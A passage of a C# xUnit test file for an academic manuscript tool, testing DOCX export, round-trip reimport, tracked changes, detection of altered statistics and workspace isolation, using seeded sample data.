using System.IO.Compression;
using System.Text;
using System.Text.Json;
using DocumentFormat.OpenXml;
using DocumentFormat.OpenXml.Packaging;
using DocumentFormat.OpenXml.Wordprocessing;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Logging.Abstractions;
using SkiliteScholar.Application.AI;
using SkiliteScholar.Application.Assistant;
using SkiliteScholar.Application.Auth;
using SkiliteScholar.Application.Export;
using SkiliteScholar.Application.Writer;
using SkiliteScholar.Domain.AI;
using SkiliteScholar.Domain.Analysis;
using SkiliteScholar.Domain.Assistant;
using SkiliteScholar.Domain.Auth;
using SkiliteScholar.Domain.Diagrams;
using SkiliteScholar.Domain.Export;
using SkiliteScholar.Domain.Literature;
using SkiliteScholar.Domain.Sources;
using SkiliteScholar.Domain.Templates;
using SkiliteScholar.Domain.Workspaces;
using SkiliteScholar.Domain.Writer;
using SkiliteScholar.Infrastructure.Auth;
using SkiliteScholar.Infrastructure.Citations;
using SkiliteScholar.Infrastructure.Diagrams;
using SkiliteScholar.Infrastructure.Export;
using SkiliteScholar.Infrastructure.Literature;
using SkiliteScholar.Infrastructure.Persistence;
using SkiliteScholar.Infrastructure.Sources;
using SkiliteScholar.Infrastructure.Templates;
using SkiliteScholar.Infrastructure.Workspaces;
using SkiliteScholar.Infrastructure.Writer;
using SkiliteScholar.Tests.Helpers;
using Xunit;
using A = DocumentFormat.OpenXml.Drawing;
using DW = DocumentFormat.OpenXml.Drawing.Wordprocessing;
using PIC = DocumentFormat.OpenXml.Drawing.Pictures;

namespace SkiliteScholar.Tests.Export;

/// <summary>
/// Phase 5 automated verification suite covering Editable DOCX Export, Round-Trip Metadata,
/// Immutable Export Snapshots, Package Security Validation, Layered Structure Recovery,
/// Citations, Statistical Discrepancies, Figures, Comments, Tracked Changes, Workspace Isolation,
/// Duplicate Detection, Non-Destructive Revisions, Draft Import, and Version Restoration.
/// </summary>
public sealed class DocxRoundTripTests
{
    private static readonly JsonSerializerOptions JsonOpts = new(JsonSerializerDefaults.Web);

    // Valid minimal 1x1 PNG bytes for embedded figure testing
    private static readonly byte[] MinimalPngBytesA = Convert.FromBase64String(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==");

    private static readonly byte[] MinimalPngBytesB = Convert.FromBase64String(
        "iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAYAAABytg0kAAAAEklEQVR42mNk+M9QzwAEjDAGACcBA/+8+98PAAAAAElFTkSuQmCC");

    private sealed class FakeContextSvc : IResearchContextService
    {
        public Task<ResearchContextSnapshot> BuildSnapshotAsync(BuildResearchContextRequest request, CancellationToken ct = default)
        {
            var assembled = new AssembledResearchContext(
                request.WorkspaceId, "RoundTrip Test Project", request.Mode, request.RequestType, request.UserPrompt,
                request.UserPrompt, null, null, [], [], [], [], [], 100, 6000, false,
                AiProviderKind.OpenAi, "gpt-4o-mini", true, request.RetrievalMode, false, null, DateTime.UtcNow);
            return Task.FromResult(new ResearchContextSnapshot("rev_rt", assembled, []));
        }
        public string FormatReadablePreview(ResearchContextSnapshot snapshot) => "Context";
    }

    private sealed class FakeAiGen : IAiGenerationService
    {
        public Task<AiGenerationResponse> GenerateTextAsync(
            string systemInstruction, string userPrompt, Guid? workspaceId = null, string? modelOverride = null,
            int? maxOutputTokens = null, float? temperature = null, bool expectJsonObject = false, CancellationToken ct = default) =>
            Task.FromResult(new AiGenerationResponse(true, Guid.NewGuid(), "{}", "r1", "gpt-4o-mini", 10, 10, AiUsageMeasurementKind.Estimated, 0m, null, 10, AiErrorCategory.None, null, DateTime.UtcNow));
    }

    private sealed class Harness : IDisposable
    {
        public required IsolatedStorageScope Scope { get; init; }
        public required IDbContextFactory<ScholarDbContext> Db { get; init; }
        public required CurrentUserContext User { get; init; }
        public required DocumentExportOrchestrator Orchestrator { get; init; }
        public required DocxRoundTripService RoundTrip { get; init; }
        public required DocumentVersionService VersionSvc { get; init; }
        public required Guid ResearcherId { get; init; }
        public required Guid WorkspaceId { get; init; }
        public required Guid SecondWorkspaceId { get; init; }
        public required Guid DocumentId { get; init; }
        public required Guid Ch1Id { get; init; }
        public required Guid Ch2Id { get; init; }
        public required Guid Ch3Id { get; init; }
        public required Guid Ref1Id { get; init; }
        public required Guid CitAnchor1Id { get; init; }
        public required Guid StatTableId { get; init; }
        public required Guid FigureAnchorId { get; init; }
        public required Guid AnalysisRunId { get; init; }
        public required Guid TraceLinkId { get; init; }

        public void Dispose() => Scope.Dispose();
    }

    private static async Task<Harness> CreateHarnessAsync()
    {
        var scope = new IsolatedStorageScope();
        Directory.CreateDirectory(scope.RootDirectory);
        Directory.CreateDirectory(Path.GetDirectoryName(scope.Paths.DatabaseFilePath)!);
        await using (var initDb = await scope.ContextFactory.CreateDbContextAsync())
        {
            await initDb.Database.MigrateAsync();
        }

        var now = DateTime.UtcNow;
        var researcherId = Guid.NewGuid();
        var wsId = Guid.NewGuid();
        var ws2Id = Guid.NewGuid();
        var docId = Guid.NewGuid();
        var doc2Id = Guid.NewGuid();
        var ch1Id = Guid.NewGuid();
        var ch2Id = Guid.NewGuid();
        var ch3Id = Guid.NewGuid();
        var ref1Id = Guid.NewGuid();
        var citAnchor1Id = Guid.NewGuid();
        var statTableId = Guid.NewGuid();
        var diagId = Guid.NewGuid();
        var figAnchorId = Guid.NewGuid();
        var analysisRunId = Guid.NewGuid();
        var traceLinkId = Guid.NewGuid();

        var storage = new WorkspaceStorageService(scope.Paths, NullLogger<WorkspaceStorageService>.Instance);
        await storage.EnsureWorkspaceDirectoriesAsync(researcherId, wsId);
        var wsRoot = storage.GetWorkspaceRootPath(researcherId, wsId);
        var pngRelPath = Path.Combine("Diagrams", "arch_fig.png");
        Directory.CreateDirectory(Path.Combine(wsRoot, "Diagrams"));
        await File.WriteAllBytesAsync(Path.Combine(wsRoot, pngRelPath), MinimalPngBytesA);

        var ch1Content = new StructuredSectionContent(1,
        [
            new StructuredBlock("paragraph", "Justify", Runs:
            [
                new StructuredInlineRun("Modern software telemetry improves reliability "),
                new StructuredInlineRun("(Mensah, 2025)", CitationAnchorId: citAnchor1Id),
                new StructuredInlineRun(" across distributed academic platforms.")
            ])
        ]);
        var ch2Content = new StructuredSectionContent(1,
        [
            new StructuredBlock("paragraph", "Justify", Runs:
            [
                new StructuredInlineRun("This chapter reviews existing empirical software engineering studies.")
            ])
        ]);
        var ch3Content = new StructuredSectionContent(1,
        [
            new StructuredBlock("paragraph", "Justify", Runs:
            [
                new StructuredInlineRun("Quantitative survey metrics are summarized in the table below.")
            ])
        ]);

        await using (var db = await scope.ContextFactory.CreateDbContextAsync())
        {
            db.ResearcherAccounts.Add(new ResearcherAccount
            {
                Id = researcherId,
                NormalizedPhoneNumber = "+233201112233",
                Status = AccountStatus.Active,
                CreatedUtc = now,
                UpdatedUtc = now
            });
            db.ResearcherProfiles.Add(new ResearcherProfile
            {
                ResearcherId = researcherId,
                FullName = "Ama Boateng",
                Institution = "Accra Technical University",
                Department = "Computer Science",
                CreatedUtc = now,
                UpdatedUtc = now
            });
            db.Workspaces.AddRange(
                new Workspace
                {
                    Id = wsId,
                    OwnerResearcherId = researcherId,
                    Title = "Telemetry Reliability Study",
                    ShortDescription = "Phase 5 round-trip test workspace",
                    ResearchDiscipline = ResearchDiscipline.SoftwareDevelopment,
                    ResearchMode = ResearchMode.Manual,
                    Status = WorkspaceStatus.Active,
                    CreatedUtc = now,
                    UpdatedUtc = now
                },
                new Workspace
                {
                    Id = ws2Id,
                    OwnerResearcherId = researcherId,
                    Title = "Second Isolated Workspace",
                    ShortDescription = "Cross-workspace isolation target",
                    ResearchDiscipline = ResearchDiscipline.SoftwareDevelopment,
                    ResearchMode = ResearchMode.Manual,
                    Status = WorkspaceStatus.Active,
                    CreatedUtc = now,
                    UpdatedUtc = now
                });

            db.AcademicSources.Add(new AcademicSource
            {
                Id = ref1Id,
                WorkspaceId = wsId,
                Title = "Telemetry Patterns in Modern Systems",
                SourceType = AcademicSourceType.JournalArticle,
                PublicationYear = 2025,
                JournalOrConference = "Journal of Software Systems",
                CreatedUtc = now,
                UpdatedUtc = now,
                Authors = [new AcademicAuthor { Id = Guid.NewGuid(), AcademicSourceId = ref1Id, DisplayName = "Kwame Mensah", FamilyName = "Mensah", GivenName = "Kwame", DisplayOrder = 0 }]
            });

            db.ResearchDocuments.AddRange(
                new ResearchDocument
                {
                    Id = docId,
                    WorkspaceId = wsId,
                    Title = "Telemetry Reliability Study",
                    CitationStyle = CitationStyleOption.APA,
                    TotalWordCount = 30,
                    TotalCharacterCount = 210,
                    ConcurrencyVersion = 3,
                    CreatedUtc = now,
                    UpdatedUtc = now,
                    Sections =
                    [
                        new ResearchDocumentSection
                        {
                            Id = ch1Id, ResearchDocumentId = docId, DisplayNumber = "1", Title = "Introduction",
                            DisplayOrder = 1, NestingLevel = 0, Classification = SectionClassification.Chapter,
                            StructuredContentJson = JsonSerializer.Serialize(ch1Content, JsonOpts),
                            PlainTextSnapshot = "Modern software telemetry improves reliability (Mensah, 2025) across distributed academic platforms.",
                            WordCount = 12, CharacterCount = 96, CreatedUtc = now, UpdatedUtc = now
                        },
                        new ResearchDocumentSection
                        {
                            Id = ch2Id, ResearchDocumentId = docId, DisplayNumber = "2", Title = "Literature Review",
                            DisplayOrder = 2, NestingLevel = 0, Classification = SectionClassification.LiteratureReview,
                            StructuredContentJson = JsonSerializer.Serialize(ch2Content, JsonOpts),
                            PlainTextSnapshot = "This chapter reviews existing empirical software engineering studies.",
                            WordCount = 9, CharacterCount = 67, CreatedUtc = now, UpdatedUtc = now
                        },
                        new ResearchDocumentSection
                        {
                            Id = ch3Id, ResearchDocumentId = docId, DisplayNumber = "3", Title = "Results and Analysis",
                            DisplayOrder = 3, NestingLevel = 0, Classification = SectionClassification.Chapter,
                            StructuredContentJson = JsonSerializer.Serialize(ch3Content, JsonOpts),
                            PlainTextSnapshot = "Quantitative survey metrics are summarized in the table below.",
                            WordCount = 9, CharacterCount = 62, CreatedUtc = now, UpdatedUtc = now
                        }
                    ]
                },
                new ResearchDocument
                {
                    Id = doc2Id,
                    WorkspaceId = ws2Id,
                    Title = "Second Isolated Manuscript",
                    CitationStyle = CitationStyleOption.APA,
                    CreatedUtc = now,
                    UpdatedUtc = now,
                    Sections =
                    [
                        new ResearchDocumentSection
                        {
                            Id = Guid.NewGuid(), ResearchDocumentId = doc2Id, DisplayNumber = "1", Title = "Overview",
                            DisplayOrder = 1, NestingLevel = 0, Classification = SectionClassification.Chapter,
                            StructuredContentJson = JsonSerializer.Serialize(StructuredSectionContent.Empty, JsonOpts),
                            PlainTextSnapshot = "Unrelated workspace text.",
                            WordCount = 3, CharacterCount = 25, CreatedUtc = now, UpdatedUtc = now
                        }
                    ]
                });

            db.DocumentCitationAnchors.Add(new DocumentCitationAnchor
            {
                Id = citAnchor1Id,
                WorkspaceId = wsId,
                ResearchDocumentId = docId,
                ResearchDocumentSectionId = ch1Id,
                ReferenceId = ref1Id,
                CitationGroupKey = "Mensah2025",
                PositionOrder = 1,
                CreatedUtc = now,
                UpdatedUtc = now
            });

            db.DiagramArtifacts.Add(new DiagramArtifact
            {
                Id = diagId,
                WorkspaceId = wsId,
                Title = "System Architecture",
                Caption = "Proposed Telemetry Pipeline",
                DiagramType = DiagramType.SystemArchitecture,
                Origin = DiagramOrigin.Manual,
                RendererVersion = "2.0",
                DefinitionJson = "{}",
                SourceSyntax = "graph TD",
                RenderedPngRelativePath = pngRelPath,
                CurrentRevisionNumber = 1,
                CreatedUtc = now,
                UpdatedUtc = now
            });

            db.DocumentFigureAnchors.Add(new DocumentFigureAnchor
            {
                Id = figAnchorId,
                WorkspaceId = wsId,
                ResearchDocumentId = docId,
                ResearchDocumentSectionId = ch1Id,
                DiagramArtifactId = diagId,
                CrossReferenceKey = "fig_arch",
                Caption = "Proposed Telemetry Pipeline",
                SourceAttribution = "Author's Design (2026)",
                PositionOrder = 1,
                CreatedUtc = now,
                UpdatedUtc = now
            });

            db.DocumentTableAnchors.Add(new DocumentTableAnchor
            {
                Id = statTableId,
                WorkspaceId = wsId,
                ResearchDocumentId = docId,
                ResearchDocumentSectionId = ch3Id,
                CrossReferenceKey = "tbl_desc_1",
                Caption = "Descriptive Statistics of System Usability",
                SourceAttribution = "Skilite Scholar Statistical Engine (Dataset Rev 1)",
                HeadersJson = JsonSerializer.Serialize(new[] { "Metric", "N", "Mean", "SD" }, JsonOpts),
                RowsJson = JsonSerializer.Serialize(new[]
                {
                    new[] { "Usability Score", "120", "4.35", "0.62" },
                    new[] { "Response Speed", "120", "4.10", "0.74" }
                }, JsonOpts),
                PositionOrder = 1,
                CreatedUtc = now,
                UpdatedUtc = now
            });

            db.ResearchAnalysisRuns.Add(new ResearchAnalysisRun
            {
                Id = analysisRunId,
                WorkspaceId = wsId,
                ResearcherId = researcherId,
                QuestionnaireId = Guid.NewGuid(),
                DatasetRevisionAtRun = 1,
                Title = "Usability Descriptive Analysis",
                Method = AnalysisMethodKind.DescriptiveSummary,
                SelectedVariablesJson = "[\"Usability Score\"]",
                ParametersJson = "{}",
                ResultsJson = "{\"mean\":4.35,\"sd\":0.62,\"n\":120}",
                ChartConfigJson = "{}",
                LinkedObjectiveIdsJson = "[]",
                LinkedResearchQuestionIdsJson = "[]",
                CreatedUtc = now
            });

            db.ResearchTraceabilityLinks.Add(new ResearchTraceabilityLink
            {
                Id = traceLinkId,
                WorkspaceId = wsId,
                ObjectiveId = Guid.NewGuid(),
                SectionId = ch1Id,
                RequirementLabel = "Objective 1",
                FindingOrConclusionSummary = "Telemetry reduces MTTR.",
                CreatedUtc = now,
                UpdatedUtc = now
            });

            await db.SaveChangesAsync();
        }

        var user = new CurrentUserContext();
        user.SetAuthenticated(researcherId, "+233201112233", "Ama Boateng", "AB", null, Guid.NewGuid());

        var profileSvc = new DocumentExportProfileService(scope.ContextFactory, user, TimeProvider.System);
        var figSvc = new DocumentFigureService(scope.ContextFactory, user, storage, TimeProvider.System);
        var tblSvc = new DocumentTableService(scope.ContextFactory, user, TimeProvider.System);
        var citFormatter = new CitationFormattingEngine();
        var refLib = new UnifiedReferenceLibraryService(scope.ContextFactory, user, new ReferenceMetadataParser(), TimeProvider.System, NullLogger<UnifiedReferenceLibraryService>.Instance);
        var featurePolicy = new FeatureAccessPolicy(user);
        var citSvc = new DocumentCitationService(scope.ContextFactory, user, refLib, citFormatter, TimeProvider.System);
        var reviewSvc = new ManuscriptReviewService(scope.ContextFactory, user, featurePolicy, citSvc, new FakeContextSvc(), new FakeAiGen(), null!, TimeProvider.System, NullLogger<ManuscriptReviewService>.Instance);
        var versionSvc = new DocumentVersionService(scope.ContextFactory, user, null!, citSvc, TimeProvider.System, NullLogger<DocumentVersionService>.Instance);

        var compiler = new AcademicDocumentCompiler(
            scope.ContextFactory, user, profileSvc, figSvc, tblSvc, citFormatter, refLib, reviewSvc, TimeProvider.System);
        var docxExporter = new AcademicDocxExporter();
        var pdfExporter = new AcademicPdfExporter();
        var orchestrator = new DocumentExportOrchestrator(
            scope.ContextFactory, user, compiler, docxExporter, pdfExporter, TimeProvider.System, NullLogger<DocumentExportOrchestrator>.Instance);
        var roundTrip = new DocxRoundTripService(
            scope.ContextFactory, user, versionSvc, TimeProvider.System, NullLogger<DocxRoundTripService>.Instance);

        return new Harness
        {
            Scope = scope,
            Db = scope.ContextFactory,
            User = user,
            Orchestrator = orchestrator,
            RoundTrip = roundTrip,
            VersionSvc = versionSvc,
            ResearcherId = researcherId,
            WorkspaceId = wsId,
            SecondWorkspaceId = ws2Id,
            DocumentId = docId,
            Ch1Id = ch1Id,
            Ch2Id = ch2Id,
            Ch3Id = ch3Id,
            Ref1Id = ref1Id,
            CitAnchor1Id = citAnchor1Id,
            StatTableId = statTableId,
            FigureAnchorId = figAnchorId,
            AnalysisRunId = analysisRunId,
            TraceLinkId = traceLinkId
        };
    }

    private static async Task<string> ExportEditableDocxAsync(Harness h, string fileName = "editable_manuscript.docx")
    {
        var outPath = Path.Combine(h.Scope.RootDirectory, fileName);
        var compReq = new ExportCompilationRequest(h.WorkspaceId, ExportScopeKind.CompleteProject, IncludeCoverPage: false, IncludeTableOfContents: false, IncludeListOfFigures: false, IncludeListOfTables: false);
        var res = await h.Orchestrator.ExportAsync(new DocumentExportRequest(
            h.WorkspaceId, compReq, ExportFormat.Docx, outPath, ConfirmProceedWithWarnings: true, ExportMode: DocxExportMode.EditableResearchDocument));
        Assert.True(res.Succeeded, res.ErrorMessage);
        Assert.NotNull(res.HistoryRecord);
        return res.HistoryRecord!.FilePath;
    }

    [Fact]
    public async Task ExportModes_AcademicSubmissionHasNoMetadata_EditableHasManifestBookmarksAndSnapshot()
    {
        using var h = await CreateHarnessAsync();

        var subPath = Path.Combine(h.Scope.RootDirectory, "submission.docx");
        var compReq = new ExportCompilationRequest(h.WorkspaceId, ExportScopeKind.CompleteProject, IncludeCoverPage: false, IncludeTableOfContents: false);
        var subRes = await h.Orchestrator.ExportAsync(new DocumentExportRequest(
            h.WorkspaceId, compReq, ExportFormat.Docx, subPath, ConfirmProceedWithWarnings: true, ExportMode: DocxExportMode.AcademicSubmission));
        Assert.True(subRes.Succeeded);

        using (var subDoc = WordprocessingDocument.Open(subRes.HistoryRecord!.FilePath, false))
        {
            Assert.Empty(subDoc.MainDocumentPart!.CustomXmlParts);
            Assert.Null(subDoc.CustomFilePropertiesPart);
            var bms = subDoc.MainDocumentPart.Document!.Body!.Descendants<BookmarkStart>().ToList();
            Assert.DoesNotContain(bms, b => b.Name?.Value?.StartsWith("sk_sec_") == true);
        }

        var editPath = await ExportEditableDocxAsync(h);
        using (var editDoc = WordprocessingDocument.Open(editPath, false))
        {
            Assert.NotEmpty(editDoc.MainDocumentPart!.CustomXmlParts);
            Assert.NotNull(editDoc.CustomFilePropertiesPart);
            var bms = editDoc.MainDocumentPart.Document!.Body!.Descendants<BookmarkStart>().Select(b => b.Name?.Value ?? "").ToList();
            Assert.Contains(bms, n => n.StartsWith("sk_sec_"));
            Assert.Contains(bms, n => n.StartsWith("sk_cit_"));
            Assert.Contains(bms, n => n.StartsWith("sk_tbl_"));
            Assert.Contains(bms, n => n.StartsWith("sk_fig_"));

            // Ensure no visible prose contains internal GUIDs or local paths
            var visibleText = editDoc.MainDocumentPart.Document.Body.InnerText;
            Assert.DoesNotContain(h.WorkspaceId.ToString("D"), visibleText);
            Assert.DoesNotContain(h.Scope.RootDirectory, visibleText);
        }

        var snaps = await h.RoundTrip.ListExportSnapshotsAsync(h.WorkspaceId);
        Assert.Single(snaps);
        Assert.Equal(DocxExportMode.EditableResearchDocument, snaps[0].ExportMode);
        Assert.Equal(64, snaps[0].ExportedFileSha256.Length);
    }

    [Fact]
    public async Task UnmodifiedRoundTrip_MatchesAllSectionsExactlyWithZeroContentChanges()
    {
        using var h = await CreateHarnessAsync();
        var path = await ExportEditableDocxAsync(h);

        var preview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path);

        Assert.True(preview.Validation.IsValid);
        Assert.True(preview.HasSkiliteMetadata);
        Assert.NotNull(preview.MatchedExportSnapshotId);
        Assert.False(preview.IsExternalDocument);
        Assert.False(preview.HasCrossWorkspaceMetadata);
        Assert.Equal(3, preview.RecoveredSections.Count);
        Assert.All(preview.RecoveredSections, s =>
        {
            Assert.Equal(ImportConfidenceLevel.ExactIdentityMatch, s.Confidence);
            Assert.False(s.HasContentChanges);
        });
        Assert.Empty(preview.MissingWorkspaceSections);
        Assert.Empty(preview.StatisticalDiscrepancies);
        Assert.Contains(preview.DetectedCitations, c => c.Kind == DocxCitationKind.SkiliteAnchor && c.Status == "Preserved");
        Assert.Contains(preview.FigureChanges, f => f.Status == "Unchanged");
    }

    [Fact]
    public async Task EditedParagraphsRenamedAddedAndRemovedSections_ReimportNonDestructivelyAndRestoreVersion()
    {
        using var h = await CreateHarnessAsync();
        var path = await ExportEditableDocxAsync(h);

        // Simulate external Word edits: edit Ch1 paragraph, rename Ch2 heading, remove Ch3, add Ch4
        using (var doc = WordprocessingDocument.Open(path, true))
        {
            var body = doc.MainDocumentPart!.Document!.Body!;
            foreach (var p in body.Elements<Paragraph>().ToList())
            {
                if (p.InnerText.Contains("Modern software telemetry"))
                {
                    p.RemoveAllChildren<Run>();
                    p.AppendChild(new Run(new Text("Revised in Microsoft Word: modern software telemetry significantly improves reliability.")));
                }
                else if (p.InnerText.Contains("Literature Review"))
                {
                    var t = p.Descendants<Text>().First();
                    t.Text = "2 Critical Literature Review";
                }
                else if (p.InnerText.Contains("Results and Analysis") || p.InnerText.Contains("Quantitative survey metrics"))
                {
                    p.Remove();
                }
            }

            body.AppendChild(new Paragraph(
                new ParagraphProperties(new ParagraphStyleId { Val = "Heading1" }),
                new Run(new Text("4 Conclusion and Future Work"))));
            body.AppendChild(new Paragraph(
                new Run(new Text("This newly added chapter summarizes the final engineering conclusions."))));
            doc.MainDocumentPart.Document.Save();
        }

        var preview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path);
        Assert.True(preview.Validation.IsValid);
        Assert.Contains(preview.RecoveredSections, s => s.TargetSectionId == h.Ch1Id && s.HasContentChanges);
        Assert.Contains(preview.RecoveredSections, s => s.TargetSectionId == h.Ch2Id && s.Confidence == ImportConfidenceLevel.ExactIdentityMatch);
        Assert.Contains(preview.RecoveredSections, s => s.IsNewSection && s.ImportedHeading.Contains("Conclusion"));
        Assert.Contains(preview.MissingWorkspaceSections, m => m.Contains("Results and Analysis"));

        // Commit non-destructive reimport
        var commit = await h.RoundTrip.CommitReimportAsync(new CommitDocxReimportRequest(
            h.WorkspaceId, path, DocxImportActionMode.ImportAsNewRevision, TrackedChangeImportMode.AcceptFinalVisible));
        Assert.True(commit.Succeeded);
        Assert.NotNull(commit.PreImportVersionId);
        Assert.NotNull(commit.PostImportVersionId);
        Assert.Equal(2, commit.UpdatedSectionCount);
        Assert.Equal(1, commit.AddedSectionCount);
        Assert.Equal(1, commit.FlaggedTraceabilityCount);

        // Verify duplicate import detection on second analyze
        var dupPreview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path);
        Assert.True(dupPreview.IsDuplicateImport);
        Assert.NotNull(dupPreview.PreviousImportUtc);

        // Verify traceability link was flagged
        await using (var db = await h.Db.CreateDbContextAsync())
        {
            var trace = await db.ResearchTraceabilityLinks.FirstAsync(t => t.Id == h.TraceLinkId);
            Assert.Contains("Needs review after Word reimport", trace.Notes);
        }

        // Restore pre-import version via IDocumentVersionService and confirm original Ch1 text returns without deleting later versions
        var restore = await h.VersionSvc.RestoreDocumentVersionAsync(h.WorkspaceId, commit.PreImportVersionId!.Value);
        Assert.True(restore.Succeeded);

        await using (var db = await h.Db.CreateDbContextAsync())
        {
            var ch1 = await db.ResearchDocumentSections.FirstAsync(s => s.Id == h.Ch1Id);
            Assert.Contains("Modern software telemetry improves reliability", ch1.PlainTextSnapshot);
            var versions = await h.VersionSvc.ListVersionsAsync(h.WorkspaceId);
            Assert.True(versions.Count >= 3); // pre-import, post-import, pre-restore/restored all preserved
        }
    }

    [Fact]
    public async Task ModifiedStatisticalTableValue_DetectedAsDiscrepancyAndNeverOverwritesAnalysisRun()
    {
        using var h = await CreateHarnessAsync();
        var path = await ExportEditableDocxAsync(h);

        // Tamper with Mean value "4.35" -> "4.99" inside Word table
        using (var doc = WordprocessingDocument.Open(path, true))
        {
            var tbl = doc.MainDocumentPart!.Document!.Body!.Elements<Table>().First();
            foreach (var txt in tbl.Descendants<Text>())
            {
                if (txt.Text == "4.35") txt.Text = "4.99";
            }
            doc.MainDocumentPart.Document.Save();
        }

        var preview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path);
        Assert.Single(preview.StatisticalDiscrepancies);
        var disc = preview.StatisticalDiscrepancies[0];
        Assert.Equal("4.35", disc.ExpectedValue);
        Assert.Equal("4.99", disc.ImportedValue);
        Assert.Equal("Mean", disc.ColumnHeader);

        // Even after commit, saved ResearchAnalysisRun MUST remain untouched
        var commit = await h.RoundTrip.CommitReimportAsync(new CommitDocxReimportRequest(h.WorkspaceId, path));
        Assert.True(commit.Succeeded);

        await using var db = await h.Db.CreateDbContextAsync();
        var run = await db.ResearchAnalysisRuns.FirstAsync(r => r.Id == h.AnalysisRunId);
        Assert.Contains("4.35", run.ResultsJson);
        Assert.DoesNotContain("4.99", run.ResultsJson);
    }

    [Fact]
    public async Task WordCommentsAndTrackedChanges_DetectedAndRespectFinalVsOriginalSelection()
    {
        using var h = await CreateHarnessAsync();
        var path = await ExportEditableDocxAsync(h);

        using (var doc = WordprocessingDocument.Open(path, true))
        {
            var mainPart = doc.MainDocumentPart!;
            var commentsPart = mainPart.AddNewPart<WordprocessingCommentsPart>();
            commentsPart.Comments = new Comments(
                new Comment(new Paragraph(new Run(new Text("Supervisor: clarify sample size here."))))
                {
                    Id = "1",
                    Author = "Dr. Mensah",
                    Date = new DateTime(2026, 12, 24, 10, 0, 0, DateTimeKind.Utc)
                });
            commentsPart.Comments.Save();

            var body = mainPart.Document!.Body!;
            var ch2Para = body.Elements<Paragraph>().First(p => p.InnerText.Contains("empirical software engineering"));
            ch2Para.AppendChild(new Run(new CommentReference { Id = "1" }));
            ch2Para.AppendChild(new InsertedRun(new Run(new Text(" ADDED_TEXT"))) { Id = "10", Author = "Dr. Mensah" });
            ch2Para.AppendChild(new DeletedRun(new Run(new DeletedText(" DELETED_TEXT"))) { Id = "11", Author = "Dr. Mensah" });
            mainPart.Document.Save();
        }

        var finalPreview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path, TrackedChangeImportMode.AcceptFinalVisible);
        Assert.Single(finalPreview.Comments);
        Assert.Equal("Dr. Mensah", finalPreview.Comments[0].Author);
        Assert.Equal(2, finalPreview.TrackedChanges.Count);
        var ch2Final = finalPreview.RecoveredSections.First(s => s.TargetSectionId == h.Ch2Id);
        Assert.Contains("ADDED_TEXT", ch2Final.PlainText);
        Assert.DoesNotContain("DELETED_TEXT", ch2Final.PlainText);

        var origPreview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, path, TrackedChangeImportMode.KeepOriginalText);
        var ch2Orig = origPreview.RecoveredSections.First(s => s.TargetSectionId == h.Ch2Id);
        Assert.DoesNotContain("ADDED_TEXT", ch2Orig.PlainText);
        Assert.Contains("DELETED_TEXT", ch2Orig.PlainText);
    }

    [Fact]
    public async Task CrossWorkspaceMetadataIsolation_TreatsForeignWorkspaceDocxAsExternal()
    {
        using var h = await CreateHarnessAsync();
        var pathFromWs1 = await ExportEditableDocxAsync(h);

        // Analyze Workspace 1's exported file inside Workspace 2!
        var preview = await h.RoundTrip.AnalyzeForImportAsync(h.SecondWorkspaceId, pathFromWs1);

        Assert.True(preview.Validation.IsValid);
        Assert.True(preview.HasCrossWorkspaceMetadata);
        Assert.True(preview.IsExternalDocument);
        Assert.False(preview.HasSkiliteMetadata);
        Assert.Null(preview.MatchedExportSnapshotId);
        Assert.DoesNotContain(preview.RecoveredSections, s => s.TargetSectionId == h.Ch1Id);
    }

    [Fact]
    public async Task ExternalWordDocx_StrippedMetadata_ExternalCitations_ReplacedAndAddedImages_AndDraftMode()
    {
        using var h = await CreateHarnessAsync();

        // 1. Ordinary external DOCX without any Skilite metadata, containing Word CITATION field, plain [4], and image
        var extPath = Path.Combine(h.Scope.RootDirectory, "external_paper.docx");
        using (var doc = WordprocessingDocument.Create(extPath, WordprocessingDocumentType.Document))
        {
            var mp = doc.AddMainDocumentPart();
            mp.Document = new Document(new Body());
            var body = mp.Document.Body!;
            body.AppendChild(new Paragraph(new ParagraphProperties(new ParagraphStyleId { Val = "Heading1" }), new Run(new Text("1 Introduction"))));
            body.AppendChild(new Paragraph(
                new Run(new Text("External draft text referencing [4] and ")),
                new SimpleField(new Run(new Text("(ExternalAuthor, 2024)"))) { Instruction = " CITATION Ext2024 \\l 1033 " }));

            // Embed a new image
            var imgPart = mp.AddImagePart(ImagePartType.Png);
            using (var ms = new MemoryStream(MinimalPngBytesB)) imgPart.FeedData(ms);
            var relId = mp.GetIdOfPart(imgPart);
            body.AppendChild(new Paragraph(new Run(new Drawing(new DW.Inline(
                new DW.Extent { Cx = 100000, Cy = 100000 },
                new DW.DocProperties { Id = 1U, Name = "Pic1" },
                new A.Graphic(new A.GraphicData(new PIC.Picture(
                    new PIC.NonVisualPictureProperties(new PIC.NonVisualDrawingProperties { Id = 1U, Name = "Pic1" }, new PIC.NonVisualPictureDrawingProperties()),
                    new PIC.BlipFill(new A.Blip { Embed = relId }, new A.Stretch(new A.FillRectangle())),
                    new PIC.ShapeProperties(new A.Transform2D(new A.Offset { X = 0, Y = 0 }, new A.Extents { Cx = 100000, Cy = 100000 }), new A.PresetGeometry { Preset = A.ShapeTypeValues.Rectangle })))
                { Uri = "http://schemas.openxmlformats.org/drawingml/2006/picture" }))))));
            mp.Document.Save();
        }

        var preview = await h.RoundTrip.AnalyzeForImportAsync(h.WorkspaceId, extPath);
        Assert.True(preview.Validation.IsValid);
        Assert.True(preview.IsExternalDocument);
        Assert.Contains(preview.RecoveredSections, s => s.TargetSectionId == h.Ch1Id && s.Confidence == ImportConfidenceLevel.ReliableStructuralMatch);
        Assert.Contains(preview.DetectedCitations, c => c.Kind == DocxCitationKind.WordBuiltInField && c.Status == "ExternalUnlinked");
        Assert.Contains(preview.FigureChanges, f => f.Status == "AddedImage");

        // Import as New Draft -> active manuscript MUST remain untouched
        var draftCommit = await h.RoundTrip.CommitReimportAsync(new CommitDocxReimportRequest(
            h.WorkspaceId, extPath, DocxImportActionMode.ImportAsNewDraft));
        Assert.True(draftCommit.Succeeded);
